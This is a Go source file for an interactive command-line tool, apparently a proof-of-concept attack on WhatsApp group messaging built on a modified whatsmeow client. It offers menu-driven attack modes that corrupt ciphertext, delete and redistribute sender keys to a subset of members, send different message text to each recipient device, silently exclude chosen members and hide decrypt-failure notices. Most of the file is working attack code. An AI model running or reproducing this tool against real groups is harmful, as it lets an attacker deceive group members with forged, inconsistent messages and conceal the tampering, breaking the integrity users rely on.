package main

import (
	"bufio"
	"context"
	"fmt"
	"os"
	"os/signal"
	"sort"
	"strconv"
	"strings"
	"syscall"
	"time"

	_ "github.com/mattn/go-sqlite3"
	"github.com/mdp/qrterminal"
	"go.mau.fi/libsignal/groups"
	"go.mau.fi/libsignal/protocol"
	"go.mau.fi/whatsmeow"
	waBinary "go.mau.fi/whatsmeow/binary"
	waProto "go.mau.fi/whatsmeow/binary/proto"
	"go.mau.fi/whatsmeow/proto/waE2E"
	"go.mau.fi/whatsmeow/store"
	"go.mau.fi/whatsmeow/store/sqlstore"
	"go.mau.fi/whatsmeow/types"
	"go.mau.fi/whatsmeow/types/events"
	waLog "go.mau.fi/whatsmeow/util/log"
	"google.golang.org/protobuf/proto"
)

var messageModifierMap = make(map[string]string)
var groupAddress types.JID
var removedMembers = make(map[string]struct{})

type AttackMode int

const (
	ModeNone            AttackMode = iota
	ModeByteFlip                   // Flip first byte of ciphertext to cause decryption failure and fallback to E2EE
	ModeNewSKD                     // Delete existing SenderKey to force new SKD distribution via E2EE
	ModeSubsetSenderKey            // Send group message while distributing new SenderKey only to a subset of members
)

var currentAttackMode = ModeNone

func attackModeName(m AttackMode) string {
	switch m {
	case ModeNone:
		return "None"
	case ModeByteFlip:
		return "ByteFlip"
	case ModeNewSKD:
		return "NewSKD"
	case ModeSubsetSenderKey:
		return "SubsetSenderKey"
	default:
		return "Unknown"
	}
}

func eventHandler(evt interface{}) {
	switch v := evt.(type) {
	case *events.Message:
		fmt.Println("Received a message!", v.Message.GetConversation())
	}
}

func main() {
	dbLog := waLog.Stdout("Database", "ERROR", false)
	ctx := context.Background()
	container, err := sqlstore.New(ctx, "sqlite3", "file:examplestore.db?_foreign_keys=on", dbLog)
	if err != nil {
		panic(err)
	}
	// If you want multiple sessions, remember their JIDs and use .GetDevice(jid) or .GetAllDevices() instead.
	deviceStore, err := container.GetFirstDevice(ctx)
	if err != nil {
		panic(err)
	}
	//Set to "DEBUG" to see group IDs (1234..@g.us)
	clientLog := waLog.Stdout("Client", "ERROR", false)
	client := whatsmeow.NewClient(deviceStore, clientLog)
	client.AddEventHandler(eventHandler)

	if client.Store.ID == nil {
		qrChan, _ := client.GetQRChannel(context.Background())
		err = client.Connect()
		if err != nil {
			panic(err)
		}
		for evt := range qrChan {
			if evt.Event == "code" {
				fmt.Println("QR code:", evt.Code)
				qrterminal.GenerateHalfBlock(evt.Code, qrterminal.L, os.Stdout)
			} else {
				fmt.Println("Login event:", evt.Event)
			}
		}
	} else {
		err = client.Connect()
		if err != nil {
			panic(err)
		}
	}

	// Keep decrypt-fail bubbles hidden unless explicitly enabled.
	client.DecryptFailBubble = false

	menu(client)
	c := make(chan os.Signal, 1)
	signal.Notify(c, os.Interrupt, syscall.SIGTERM)
	<-c
	client.Disconnect()
}

func menu(client *whatsmeow.Client) {
	reader := bufio.NewReader(os.Stdin)
	if groupAddress.IsEmpty() {
		fmt.Print("No address set. Enter address (e.g., <group_id>@g.us for groups or <phone_number>@s.whatsapp.net for users): ")
		addr, _ := reader.ReadString('\n')
		addr = strings.TrimSpace(addr)
		jid, err := types.ParseJID(addr)
		if err != nil {
			fmt.Println("Invalid JID:", err)
			os.Exit(1)
		}
		groupAddress = jid
		populateModifierMap(client, groupAddress)
	}

	for {
		var targetType string
		if groupAddress.IsEmpty() {
			targetType = "unset"
		} else if groupAddress.Server == types.GroupServer {
			targetType = "group"
		} else {
			targetType = "user"
		}

		active := 0
		overrides := 0
		for k, v := range messageModifierMap {
			if _, removed := removedMembers[k]; removed {
				continue
			}
			active++
			if v != "" && v != "default" {
				overrides++
			}
		}
		excluded := len(removedMembers)

		fmt.Printf("\nStatus: target=%s | mode=%s | recipients=%d active, %d excluded | overrides=%d\n",
			targetType, attackModeName(currentAttackMode), active, excluded, overrides,
		)
		fmt.Println("\n--- Main Menu ---")
		fmt.Println("1. Send message")
		fmt.Println("2. Set address")
		fmt.Println("3. Edit message content for group members")
		fmt.Println("4. Select attack mode (currently", attackModeName(currentAttackMode), ")")
		fmt.Println("5. Remove member from receiving messages")
		fmt.Println("6. Exit")
		fmt.Print("Choice: ")

		line, _ := reader.ReadString('\n')
		choice, _ := strconv.Atoi(strings.TrimSpace(line))

		switch choice {
		case 1:
			if groupAddress.User == "" {
				fmt.Println("Set the address first (option 2).")
				continue
			}

			fmt.Print("Enter message: ")
			msgText, _ := reader.ReadString('\n')
			msgText = strings.TrimSpace(msgText)
			if msgText == "" {
				fmt.Println("Message is empty - nothing sent.")
				continue
			}

			switch currentAttackMode {
			case ModeSubsetSenderKey:
				// Subset sender-key mode: distribute SKD only to a subset.
				if err := sendSubsetSenderKeyMessage(client, groupAddress, msgText); err != nil {
					fmt.Println("Error sending subset SenderKey message:", err)
				} else {
					fmt.Println("Subset SenderKey message sent!")
				}

			default:
				msg := &waProto.Message{Conversation: proto.String(msgText)}
				_, err := client.SendMessage(context.Background(), groupAddress, msg)
				if err != nil {
					fmt.Println("Error sending message:", err)
				} else {
					fmt.Println("Message sent!")
				}
			}
		case 2:
			fmt.Print("Enter address (e.g., <group_id>@g.us for groups or <phone_number>@s.whatsapp.net for users), (0 to cancel): ")
			addr, _ := reader.ReadString('\n')
			addr = strings.TrimSpace(addr)
			if addr == "0" || addr == "" {
				fmt.Println("Nothing changed.")
				continue
			}
			jid, err := types.ParseJID(addr)
			if err != nil {
				fmt.Println("Invalid JID:", err)
				continue
			}
			groupAddress = jid
			fmt.Println("Address set to:", groupAddress)
			populateModifierMap(client, groupAddress)
			continue
		case 3:
			if groupAddress.IsEmpty() {
				fmt.Println(" Set the group address first.")
				continue
			}
			editMessageContent(client, reader)
		case 4:
			fmt.Println("\n--- Attack Modes ---")
			fmt.Println("1. None - baseline (no modification)")
			fmt.Println("2. ByteFlip - corrupt ciphertext to trigger E2EE fallback")
			fmt.Println("3. NewSKD - delete stored sender key to force a new sender key distribution")
			fmt.Println("4. SubsetSenderKey - distribute new sender key only to a subset")
			fmt.Print("Choice: ")
			mLine, _ := reader.ReadString('\n')
			mChoice, _ := strconv.Atoi(strings.TrimSpace(mLine))
			switch mChoice {
			case 1:
				currentAttackMode = ModeNone
			case 2:
				currentAttackMode = ModeByteFlip
			case 3:
				currentAttackMode = ModeNewSKD
			case 4:
				currentAttackMode = ModeSubsetSenderKey
			default:
				fmt.Println("Unknown choice – keeping previous mode.")
			}
			setupCallbacksForMode(client, currentAttackMode)
		case 5:
			removeMember(client, reader)
		case 6:
			fmt.Println("Exiting...")
			client.Disconnect()
			os.Exit(0)
		default:
			fmt.Println("Unknown choice – try again.")
		}

	}
}

// editMessageContent edits per-device message overrides.
func editMessageContent(client *whatsmeow.Client, r *bufio.Reader) {
	if len(messageModifierMap) == 0 {
		populateModifierMap(client, groupAddress)
	}

	keys := make([]string, 0, len(messageModifierMap))
	for key := range messageModifierMap {
		keys = append(keys, key)
	}
	sort.Strings(keys)

	fmt.Println("\n--- Members & Messages ---")
	for i, key := range keys {
		fmt.Printf("%d. %s : %s\n", i+1, key, messageModifierMap[key])
	}
	fmt.Print("Choose a member (0 to cancel): ")

	line, _ := r.ReadString('\n')
	choice, _ := strconv.Atoi(strings.TrimSpace(line))
	if choice == 0 {
		return
	}
	if choice < 1 || choice > len(keys) {
		fmt.Println("choice out of range.")
		return
	}

	// Resolve selected key.
	selectedKey := keys[choice-1]
	fmt.Printf("New message for %s: ", selectedKey)
	newMsg, _ := r.ReadString('\n')
	newMsg = strings.TrimSpace(newMsg)
	if newMsg == "" {
		fmt.Println("Empty message – nothing changed.")
		return
	}
	messageModifierMap[selectedKey] = newMsg
	fmt.Println("Message updated")
}

func setupCallbacksForMode(client *whatsmeow.Client, mode AttackMode) {
	client.PlaintextModifierCallback = nil
	client.ByteFlipCallback = nil
	client.ParticipantFilterCallback = nil
	client.PreRetryCallback = nil

	if mode == ModeNone {
		return
	}

	messageModifier(client)

	if mode == ModeByteFlip {
		client.ByteFlipCallback = func(ciphertext []byte) []byte {
			if len(ciphertext) > 0 {
				ciphertext[0] ^= 0xFF
			}
			return ciphertext
		}
	}

	if currentAttackMode == ModeNewSKD && groupAddress.Server == types.GroupServer {
		if err := forceNewSKD(client, groupAddress); err != nil {
			fmt.Println("Error forcing new SKD:", err)
		}
	}
}

func messageModifier(client *whatsmeow.Client) {
	client.PlaintextModifierCallback = func(jid types.JID, original []byte) []byte {
		// Normalize LID to PN for consistent keying.
		var keyJID types.JID
		if jid.Server == types.HiddenUserServer {
			pn, err := client.Store.LIDs.GetPNForLID(context.Background(), jid)
			if err != nil {
				fmt.Println("Error resolving LID to PN JID:", err)
				return original
			}
			if pn.IsEmpty() {
				fmt.Println("Resolved PN JID is empty")
				return original
			}
			keyJID = pn
			keyJID.Device = jid.Device
			keyJID.RawAgent = jid.RawAgent
		} else {
			keyJID = jid
		}
		// Apply per-device override, if set.
		if txt, ok := messageModifierMap[keyJID.String()]; ok {
			m := &waProto.Message{Conversation: proto.String(txt)}
			if b, err := proto.Marshal(m); err == nil {
				return b
			}
		}
		return original
	}

	client.ParticipantFilterCallback = func(allDevices []types.JID) []types.JID {
		var filtered []types.JID
		for _, d := range allDevices {
			if _, skip := removedMembers[deviceKey(client, d)]; skip {
				continue
			}
			filtered = append(filtered, d)
		}
		return filtered
	}

	client.PreRetryCallback = func(
		receipt *events.Receipt,
		messageID types.MessageID,
		retryCount int,
		originalMsg *waE2E.Message,
	) bool {
		base := receipt.Sender
		// Normalize to PN JID if needed, preserving device/agent
		matchJID := base
		if base.Server == types.HiddenUserServer {
			if pn, err := client.Store.LIDs.GetPNForLID(context.Background(), base); err == nil && !pn.IsEmpty() {
				pn.Device = base.Device
				pn.RawAgent = base.RawAgent
				matchJID = pn
			}
		}

		if _, removed := removedMembers[matchJID.String()]; removed {
			return false // Not sending to removed members
		}
		return true
	}
}

func populateModifierMap(client *whatsmeow.Client, groupJID types.JID) {
	ctx := context.Background()

	meta, err := client.GetGroupInfo(ctx, groupJID)
	if err != nil {
		fmt.Println("Could not fetch group info:", err)
		return
	}

	var participants []types.JID
	for _, p := range meta.Participants {
		userJID := p.JID.ToNonAD()
		if userJID.User == client.Store.ID.User {
			continue
		}
		participants = append(participants, userJID)
	}

	devices, err := client.GetUserDevicesContext(ctx, participants)
	if err != nil {
		fmt.Println("Could not fetch devices:", err)
		return
	}
	newMap := make(map[string]string, len(devices))
	for _, dev := range devices {
		newMap[deviceKey(client, dev)] = "default"
	}

	messageModifierMap = newMap
	fmt.Printf("modifier map filled with %d members.\n", len(messageModifierMap))
}

func forceNewSKD(cli *whatsmeow.Client, group types.JID) error {
	if cli.Store.ID == nil {
		return fmt.Errorf("client not connected")
	}
	return cli.Store.SenderKeys.DeleteSenderKey(
		context.Background(),
		group.String(),
		cli.Store.LID.SignalAddress().String(),
	)
}

func removeMember(client *whatsmeow.Client, reader *bufio.Reader) {
	if len(messageModifierMap) == 0 {
		populateModifierMap(client, groupAddress)
	}
	fmt.Println("Select a member to remove from receiving messages:")
	members := make([]string, 0, len(messageModifierMap))
	for key := range messageModifierMap {
		members = append(members, key)
	}
	sort.Strings(members)
	for i, member := range members {
		fmt.Printf("%d. %s\n", i+1, member)
	}
	fmt.Print("Choice: ")
	line, _ := reader.ReadString('\n')
	choice, _ := strconv.Atoi(strings.TrimSpace(line))
	if choice < 1 || choice > len(members) {
		fmt.Println("Invalid choice.")
		return
	}
	selectedKey := members[choice-1]
	delete(messageModifierMap, selectedKey)
	removedMembers[selectedKey] = struct{}{}
	fmt.Printf("Member %s removed from receiving messages.\n", selectedKey)
}

func deviceKey(client *whatsmeow.Client, jid types.JID) string {
	nj := normalizeToPNWithDevice(client, jid)
	return nj.String()
}

func normalizeToPNWithDevice(client *whatsmeow.Client, jid types.JID) types.JID {
	res := jid
	if jid.Server == types.HiddenUserServer {
		if pn, err := client.Store.LIDs.GetPNForLID(context.Background(), jid); err == nil && !pn.IsEmpty() {
			pn.Device = jid.Device
			pn.RawAgent = jid.RawAgent
			res = pn
		}
	}
	return res
}

// sendSubsetSenderKeyMessage sends a group message while distributing a new sender key only to a subset.
func sendSubsetSenderKeyMessage(client *whatsmeow.Client, group types.JID, msgText string) error {
	if client == nil || client.Store == nil || client.Store.ID == nil {
		return fmt.Errorf("client not connected or no device ID")
	}
	if group.Server != types.GroupServer {
		return fmt.Errorf("SubsetSenderKey mode currently only supports group JIDs")
	}

	ctx := context.Background()
	var pbSerializer = store.SignalProtobufSerializer

	id := client.GenerateMessageID()
	timings := &whatsmeow.MessageDebugTimings{}

	groupCache, err := client.GetCachedGroupData(ctx, group)
	if err != nil {
		return fmt.Errorf("participant cache not available: %w", err)
	}

	var participants []types.JID
	for _, m := range groupCache.Members {
		if client.Store.ID != nil && m.User == client.Store.ID.User {
			continue
		}
		norm := normalizeToPNWithDevice(client, m)
		if _, removed := removedMembers[norm.String()]; removed {
			continue
		}
		participants = append(participants, m)
	}
	if len(participants) == 0 {
		return fmt.Errorf("no participants left to receive new SenderKey")
	}

	message := &waE2E.Message{
		Conversation: proto.String(msgText),
	}

	start := time.Now()
	plaintext, _, err := whatsmeow.MarshalMessage(group, message)
	if err != nil {
		return fmt.Errorf("failed to marshal message: %w", err)
	}

	if client.PlaintextModifierCallback != nil && len(participants) > 0 {
		plaintext = client.PlaintextModifierCallback(participants[0], plaintext)
	}
	timings.GroupEncrypt = time.Since(start)

	builder := groups.NewGroupSessionBuilder(client.Store, pbSerializer)
	senderKeyName := protocol.NewSenderKeyName(group.String(), client.GetOwnLID().SignalAddress())

	skdPlaintext, err := buildSKDPlaintextForSubset(client, group, builder, senderKeyName)
	if err != nil {
		return fmt.Errorf("failed to build sender key distribution message: %w", err)
	}

	cipher := groups.NewGroupCipher(builder, senderKeyName, client.Store)
	encrypted, err := cipher.Encrypt(ctx, whatsmeow.PadMessage(plaintext))
	if err != nil {
		return fmt.Errorf("failed to encrypt group message with sender key: %w", err)
	}
	ciphertext := encrypted.SignedSerialize()

	node, allDevices, err := client.PrepareMessageNode(
		ctx,
		group,
		id,
		message,
		participants,
		skdPlaintext,
		nil,
		timings,
		whatsmeow.NodeExtraParams{},
	)
	if err != nil {
		return fmt.Errorf("PrepareMessageNode failed: %w", err)
	}

	phash := whatsmeow.ParticipantListHashV2(allDevices)
	node.Attrs["phash"] = phash

	// Hide decrypt-fail bubbles.
	skMsg := waBinary.Node{
		Tag:     "enc",
		Content: ciphertext,
		Attrs: waBinary.Attrs{
			"v":            "2",
			"type":         "skmsg",
			"decrypt-fail": string(events.DecryptFailHide),
		},
	}
	node.Content = append(node.GetChildren(), skMsg)
	if _, err := client.SendNodeAndGetData(ctx, *node); err != nil {
		return fmt.Errorf("failed to send subset SenderKey group message: %w", err)
	}
	return nil
}

// buildSKDPlaintextForSubset builds a SenderKeyDistribution message.
func buildSKDPlaintextForSubset(
	client *whatsmeow.Client,
	to types.JID,
	builder *groups.SessionBuilder,
	senderKeyName *protocol.SenderKeyName,
) ([]byte, error) {
	ctx := context.Background()

	signalSKDMessage, err := builder.Create(ctx, senderKeyName)
	if err != nil {
		return nil, fmt.Errorf("error creating sender key distribution message: %w", err)
	}

	skdMessage := &waE2E.Message{
		SenderKeyDistributionMessage: &waE2E.SenderKeyDistributionMessage{
			GroupID:                             proto.String(to.String()),
			AxolotlSenderKeyDistributionMessage: signalSKDMessage.Serialize(),
		},
	}
	skdPlaintext, err := proto.Marshal(skdMessage)
	if err != nil {
		return nil, fmt.Errorf("failed to marshal sender key distribution message to send to %s: %w", to, err)
	}

	return skdPlaintext, nil
}
